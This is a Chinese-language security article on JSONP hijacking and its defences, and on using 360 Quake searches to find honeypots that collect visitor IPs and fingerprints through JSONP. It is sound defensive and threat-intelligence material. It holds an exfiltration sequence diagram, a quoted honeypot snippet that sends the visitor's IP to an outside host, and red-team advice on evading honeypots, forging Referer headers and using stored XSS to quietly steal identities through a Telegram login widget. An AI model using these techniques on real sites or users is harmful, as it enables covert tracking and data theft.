---
title: JSONP蜜罐检测与360 Quake指纹识别实战
description: 系统梳理 JSONP 劫持原理、蜜罐利用 JSONP 窃取访问者 IP 与指纹的攻击链，以及基于 360 Quake 的蜜罐指纹识别、关联分析与批量发现方法论
category: program-analysis
tags:
- JSONP
- 蜜罐
- 360 Quake
- 网络空间测绘
- 威胁情报
- 攻防对抗
- 指纹识别
- JSONP劫持
- IP窃取
- 蓝队溯源
date: '2024-01-15'
updated: '2026-11-19'
---

## JSONP 原理与跨域机制

### 同源策略限制与 Script 标签特性

在 Web 通信中，AJAX 请求受同源策略限制，无法直接发起跨域请求。但 `<script>` 标签的 `src` 属性可加载跨域 JavaScript 脚本，JSONP（JSON with Padding）利用这一特性实现跨域数据传输。

**核心流程**：
1. 客户端页面插入带有跨域 URL 的 `<script>` 标签，URL 参数中指定回调函数名（如 `callback=jsontest`）
2. 服务端返回调用该回调函数的 JavaScript 代码，将 JSON 数据作为参数传入
3. 浏览器执行该脚本，触发回调函数，完成跨域数据获取

```html
<!-- 客户端示例 -->
<script src="http://localhost:8080/test01/dom01?callback=jsontest"></script>
<script>
  function jsontest(data) { alert(JSON.stringify(data)); }
</script>
```

```java
// 服务端示例（Spring MVC）
@RequestMapping("/dom01")
@ResponseBody
public String dom01(String callback) {
    return callback + "({'ip':'192.168.1.1','ua':'Mozilla/5.0'})";
}
```

### 与 CORS 的区别

| 特性 | JSONP | CORS |
|------|-------|------|
| 支持方法 | 仅 GET | 支持所有 HTTP 方法 |
| 兼容性 | 老旧浏览器全支持 | 现代浏览器支持 |
| 安全性 | 易受劫持攻击 | 可精细控制源、头、凭据 |
| 数据类型 | 仅脚本可执行响应 | 任意数据格式 |

> **关联阅读**：[[cookie-security-fundamentals]] 中同源策略判定规则与 Cookie 作用域机制。

## JSONP 劫持攻击原理与危害

### 攻击定义与归类

**JSON 劫持**（JSON Hijacking）属于 CSRF（跨站请求伪造）攻击范畴。2008 年国外安全研究人员首次披露 JSONP 带来的风险：当网站通过 JSONP 方式跨域（通常为子域）传递用户认证后的敏感信息时，攻击者可构造恶意页面诱导受害者访问，截取敏感数据。

### 攻击前提条件

1. 目标站点存在 JSONP 接口且返回敏感信息（用户画像、令牌、隐私数据）
2. 接口未校验 `Referer` 头或校验可绕过
3. 受害者已登录目标站点，Cookie 未失效
4. 受害者访问攻击者构造的恶意页面（含 `<script src="目标JSONP接口">`）

### 与 CSRF 的异同对比

| 维度 | JSONP 劫持 | 传统 CSRF |
|------|------------|-----------|
| 利用标签 | 仅 `<script>` | `<img>`、`<form>`、`<iframe>`、`<link>` 等 |
| 核心目的 | **窃取敏感数据**（读） | **执行敏感操作**（写/状态改变） |
| 数据流向 | 目标站点 → 攻击者页面 | 攻击者页面 → 目标站点 |
| 防御核心 | 校验 `Referer` / `Origin`、设置 `Content-Type: application/json` | 同源校验、Anti-CSRF Token、SameSite Cookie |

### 典型攻击链示意

```mermaid
sequenceDiagram
    participant V as 受害者浏览器
    participant A as 攻击者恶意页面
    participant T as 目标站点(JSONP接口)
    V->>A: 访问恶意页面
    A->>V: 返回含 <script src="T/jsonp?callback=steal"> 的 HTML
    V->>T: 请求 JSONP 接口（携带 Cookie）
    T->>V: 返回 steal({sensitive_data})
    V->>A: 执行 steal()，数据外带至攻击者服务器
```

> **关联阅读**：[[http-header-forgery-stored-xss]] 中 `X-Forwarded-For` 等头伪造导致的存储型 XSS，常与 JSONP 劫持组合利用；[[ssrf-bypass-techniques]] 中回调参数可被用于 SSRF 攻击内网服务。

## JSONP 漏洞防御体系

### 服务端加固措施

1. **严格校验 `Referer` / `Origin` 头**
   - 仅允许受信任域名（含子域）发起请求
   - 可防御 90% 以上 JSONP 劫持尝试
2. **设置响应头 `Content-Type: application/json; charset=utf-8`**
   - 防止浏览器将响应作为脚本执行，缓解 XSS 风险
3. **回调函数名白名单校验**
   - 限制 `callback` 参数仅允许字母数字下划线，拒绝括号、分号等代码注入字符
4. **敏感接口禁用 JSONP，改用 CORS + 凭据模式**
   - `Access-Control-Allow-Credentials: true` 配合显式白名单源
5. **引入一次性 Token 机制**
   - 每次 JSONP 请求需携带服务端下发的一次性 `token` 参数，服务端校验后单次有效

### 客户端安全实践

- 避免在 JSONP 回调中直接 `eval()` 或动态执行返回数据
- 对返回数据进行结构化校验（字段白名单、类型检查）
- 关键业务流程改用 `fetch()` + CORS，彻底移除 JSONP 依赖

> **关联阅读**：[[php-application-security-hardening]] 中安全响应头配置最佳实践；[[java-preparedstatement-sql-injection-defense]] 中参数化查询思想同理适用于回调参数校验。

## 基于 360 Quake 的 JSONP 蜜罐批量发现方法论

### 核心洞察：蜜罐利用 JSONP 窃取访问者指纹

蓝队部署蜜罐时，常嵌入第三方 JSONP 接口（如 `api.ipify.org`、`ipinfo.io`）获取访问者公网 IP、User-Agent、地理位置等指纹，再将指纹回传至溯源平台。这种**“无感指纹采集”**特征可被网络空间测绘引擎捕获。

### Quake 搜索语法体系

360 Quake 提供 `link_script_url` 字段索引页面中 `<script src="...">` 的 URL，结合 `body` 字段全文检索，可构建多层级蜜罐发现模型。

#### 第一层：通用 JSONP 特征宽泛搜索

```plaintext
link_script_url:"jsonp" OR link_script_url:"callback"
```
- 开启 **排除蜜罐** 与 **数据去重** 开关，减少噪音
- 观察返回页面中 `<script>` 引用的第三方 JSONP 服务

#### 第二层：IP 采集类蜜罐精准定位

```plaintext
link_script_url:"callback" AND link_script_url:"getIP"
```
- 实测近一年约 **5,000+ 独立 IP** 嵌入 `api.ipify.org?format=jsonp&callback=getIP` 等接口
- 典型响应：`getIP({"ip":"x.x.x.x"})`，前端 JS 即可拿到访问者真实出口 IP

#### 第三层：溯源回传行为关联分析

观察 HTML/JS 源码，发现部分蜜罐在获取 IP 后，通过 `window.open` 或 `XMLHttpRequest` 将指纹回传：

```javascript
// 典型蜜罐代码片段
var ip = getIP(); // 从 JSONP 回调获得
window.open("http://107.172.22.132:8081/ngnix/jregs.html?idC=" + ip);
```
- 微步在线等威胁情报平台标记 `107.172.22.132` 具恶意行为
- 进一步细化搜索语法：
```plaintext
link_script_url:"callback" AND link_script_url:"getIP" 
AND body:"window.open" AND body:"jregs.html"
```
- 精准命中 **43 个 IP**，特征一致：无 `favicon`、无 `title`、JS 代码高度同构

#### 第四层：已知蜜罐组件指纹匹配（QQ Music 等开源蜜罐列表）

某开源蜜罐项目使用 QQ Music JSONP 接口并经混淆压缩。通过特征字符串反查：

```plaintext
response:"mozRTCPeerConnection" AND country:"China" 
AND NOT favicon:"06528cc6cc68ca93264a7ca4f6fcc900"
```
- 解码混淆 JS（如 `_0x5ee3`），发现大量指纹采集关键词
- 无头浏览器访问触发 `XHR POST` 回传 IP 与 `navigator.userAgent`
- 正常 Nginx 默认页**不会**发起 XHR 且无 `<script>` 标签，可作为异常判据

> **关联阅读**：[[360-quake-search-syntax-usage-tips]] 详细记录了 `link_script_url`、`body` 组合语法及 JSONP 蜜罐检测专用模型；[[quake-cdn-asset-discovery-capabilities]] 介绍 Quake CDN 资产发现与指纹库能力；[[arl-continuous-asset-monitoring-fingerprint-detection]] 中 ARL 持续化监控亦接入 Quake 作为在线资产搜集源。

### 蜜罐指纹画像总结表

| 维度 | 典型特征 | 检测手段 |
|------|----------|----------|
| **资源引用** | `<script src="https://api.ipify.org?format=jsonp&callback=...">` | `link_script_url:"callback" AND link_script_url:"getIP"` |
| **前端行为** | `window.open`/`fetch`/`XMLHttpRequest` 回传 IP+UA | `body:"window.open" AND body:"jregs.html"` |
| **页面特征** | 无 `favicon`、无 `title`、极简 HTML、JS 高度同构 | 去重 + 相似度聚类 |
| **回传基建** | 固定 IP/域名、非标准端口（8081）、路径含 `jregs`/`register`/`collect` | 威胁情报关联（微步、VT、Quake 历史解析） |
| **混淆对抗** | JS 混淆（十六进制、变量重命名）、压缩、动态解码 | 无头浏览器动态执行 + AST 还原 |

## 扩展场景：第三方登录组件的 JSONP 攻击面

### Telegram Login Widget 案例

Telegram 官方提供回调式登录按钮生成器，需引入 `https://telegram.org/js/telegram-widget.js`。Quake 搜索该 JS 引用：

```plaintext
link_script_url:"telegram-widget.js"
```
- 全网约 **1,000+ IP** 嵌入该组件
- 组件校验调用域名，首次需用户交互授权，**授权后无感获取用户名、ID 等敏感信息**
- 适用场景：存储型 XSS、前端渲染可控页面（评论区、个人主页等），诱导管理员触发授权后持久化窃取

> **启示**：任何基于 JSONP/回调的第三方登录、支付、分享组件，均可能成为**“授权后无感指纹采集”**的载体，纳入蜜罐指纹库监控。

## 实战工作流：从 Quake 发现到威胁情报产出

```mermaid
flowchart TD
    A[Quake 语法检索] --> B[候选 IP 集合]
    B --> C{特征分级}
    C -->|IP采集型| D[提取回传地址/参数]
    C -->|组件指纹型| E[识别第三方组件版本/配置]
    C -->|混淆对抗型| F[无头浏览器动态执行 + AST 还原]
    D --> G[威胁情报关联<br/>微步/VT/被动DNS/历史解析]
    E --> G
    F --> G
    G --> H[蜜罐基建画像入库]
    H --> I[持续化监控规则生成<br/>ARL/ObserverWard/自定义]
    I --> J[攻防演练实战应用<br/>红队规避/蓝队溯源]
```

### 工具链集成建议

| 阶段 | 推荐工具/平台 | 关键能力 |
|------|---------------|----------|
| **资产测绘** | 360 Quake、FOFA、ZoomEye | `link_script_url`、`body`、HTTP 响应指纹 |
| **指纹识别** | ObserverWard、FingerprintHub、ARL-Finger-ADD | Web 指纹规则化、社区化指纹库 |
| **持续监控** | ARL、OneForAll、Chaos、RapidDNS | 子域名枚举、端口服务识别、变更告警 |
| **动态分析** | Puppeteer/Playwright + 自定义脚本 | JS 混淆还原、网络请求捕获、DOM 快照 |
| **情报关联** | 微步在线、VirusTotal、PassiveTotal、Quake 历史数据 | IP/域名/证书/组件关联图谱 |

> **关联阅读**：[[src-asset-collection-vulnerability-hunting-workflow]] 完整记录 SRC 漏洞挖掘侦察阶段方法论；[[observerward-0x727-web-fingerprint-tool]] 介绍 Rust 编写的指纹识别工具与社区指纹库；[[deep-protocol-feature-analysis]] 剖析 Quake 深度协议特征提取与 AI 分析技术栈。

## 红队视角：JSONP 蜜罐识别与规避策略

### 蜜罐识别清单（红队侧）

1. **被动指纹扫描**：访问目标页面前，先用 Quake/FOFA 历史快照检查是否存在上述 JSONP 蜜罐特征
2. **主动探测**：
   - 请求页面，解析 `<script src>` 列表，匹配已知 JSONP 蜜罐接口清单
   - 执行 JS（无头浏览器），监控网络请求：是否向非业务域名发送 `IP`、`UA`、`Canvas指纹`、`WebRTC` 等
3. **环境一致性校验**：
   - 蜜罐常部署在云服务器（IDC IP 段）、无真实业务流量、页面极简
   - 对比 `favicon`、`title`、资源加载时序、Cookie 作用域等与真实业务差异

### 规避与对抗技术

| 技术 | 原理 | 适用场景 | 局限 |
|------|------|----------|------|
| **禁用/拦截 JSONP 请求** | 浏览器扩展/代理层拦截 `api.ipify.org` 等已知接口 | 自动化扫描器、爬虫 | 蜜罐可自建 JSONP 接口、更换域名 |
| **伪造 Referer/Origin** | 发送请求时伪造为业务域名 | 绕过 Referer 校验的 JSONP 劫持利用 | 现代浏览器限制自定义 `Referer`，需中间人/代理 |
| **隔离执行环境** | 无头浏览器 + 容器沙箱 + 网络命名空间隔离 | 样本动态分析、蜜罐探测 | 硬件指纹（GPU、Canvas、AudioContext）难以完全伪造 |
| **流量混淆与隧道** | 域前置、CDN 前置、加密隧道（如 [[frp内网渗透应用]]、[[c2-redirectors-malleable-c2-profiles]]） | C2 通信、数据外带 | 不解决页面指纹采集本身，仅隐藏回传流量 |

> **关联阅读**：[[redteam-hw-opsec-guidelines]] 红队演练全流程 OPSEC 守则；[[memory-scanning-tools-evasion-techniques]] 内存扫描对抗技术；[[inceptor-av-edr-evasion-framework]] 免杀框架集成指纹规避模块。

## 蓝队视角：蜜罐建设与溯源效能提升

### 高交互蜜罐 JSONP 埋点设计原则

1. **业务拟真度**：页面需包含真实业务的 `favicon`、`title`、资源引用、Cookie 作用域、AJAX 交互路径
2. **指纹采集最小化**：仅采集溯源必要字段（IP、UA、时间戳），避免过度采集触发红队告警
3. **回传通道隐蔽化**：
   - 复用业务合法域名/子域（如 `log.business.com/collect`）
   - 使用 HTTPS + 证书透明度日志一致的证书
   - 负载均衡/ CDN 前置，隐藏真实回传服务器 IP
4. **动态变化**：定期轮换 JSONP 回调函数名、回传参数名、页面结构，对抗指纹静态匹配

### 溯源效能度量指标

| 指标 | 定义 | 目标值 |
|------|------|--------|
| **指纹采集率** | 访问蜜罐页面的独立 IP 中，成功回传指纹的比例 | > 95% |
| **误报率** | 正常业务流量/搜索引擎爬虫被误判为攻击者的比例 | < 1% |
| **关联成功率** | 回传指纹与历史攻击活动（攻击日志、威胁情报、样本沙箱）成功关联的比例 | > 60% |
| **溯源时效** | 从攻击者触发蜜罐到输出画像报告的时间 | < 30 分钟 |

### 与态势感知平台集成

- 将蜜罐指纹（IP、UA、Cookie、行为序列）实时推送至 SIEM/SOAR
- 关联 [[360-quake-extended-threat-intelligence-application]] 所述 C2 基础设施关联分析流程
- 接入 [[threat-attribution-tracing-techniques]] 攻击溯源技术体系：IP 归属、样本关联、基建重用、人员画像

## 总结与展望

### 核心结论

1. **JSONP 机制天然适合无感指纹采集**：跨域脚本执行特性使其成为蜜罐获取访问者真实 IP、UA 等指纹的“零成本”通道。
2. **网络空间测绘重塑蜜罐发现范式**：从“被动等待触发”转为“主动全网指纹扫描 + 关联分析 + 持续化监控”，Quake `link_script_url` 等深度协议特征是核心抓手。
3. **攻防对抗进入指纹层面**：红队需具备蜜罐指纹识别与环境伪造能力；蓝队需构建高拟真、低感知、强关联的蜜罐体系。

### 后续研究方向

- **JSONP 蜜罐指纹自动化提取**：基于 AST 分析 + 动态执行，自动化生成 ObserverWard/ARL 指纹规则
- **跨协议指纹关联**：将 JSONP 采集的 IP 与主动扫描（端口、服务、漏洞）、被动 DNS、证书透明度日志多源融合
- **对抗样本生成**：针对指纹识别模型（CNN 视觉、NLP 文本、图网络关联）生成对抗样本，评估蜜罐隐蔽性
- **标准化蜜罐指纹库建设**：推动社区共享 JSONP 蜜罐指纹特征库（类似 FingerprintHub），降低重复造轮子成本

## 参考资料与延伸阅读

1. JSONP 劫持原理分析 — CSDN 博客《JSONP 劫持漏洞原理与防御》
2. Telegram Login Widget 官方文档 — `https://core.telegram.org/widgets/login`
3. 360 Quake 搜索语法手册 — 官方帮助中心 `link_script_url`、`body` 字段说明
4. [[360-quake-search-syntax-usage-tips]] — JSONP 蜜罐检测专用语法模型与实战溯源案例
5. [[360-quake-extended-threat-intelligence-application]] — 从样本溯源到全网资产测绘的完整威胁情报生产流程
6. [[arl-continuous-asset-monitoring-fingerprint-detection]] — ARL 持续化监控与自定义指纹接入实战
7. [[observerward-0x727-web-fingerprint-tool]] — Rust 编写的指纹识别工具与社区化指纹库 FingerprintHub
8. [[redteam-hw-opsec-guidelines]] — 红队演练全流程 OPSEC 标准化检查清单
9. [[threat-attribution-tracing-techniques]] — 攻击溯源手法体系与实战案例
10. [[deep-protocol-feature-analysis]] — 360 Quake 深度协议特征技术体系与 AI 分析栈

## 来源

- [360Quake空间测绘-202011-202304_38](../sources/360Quake空间测绘-202011-202304_38.md)
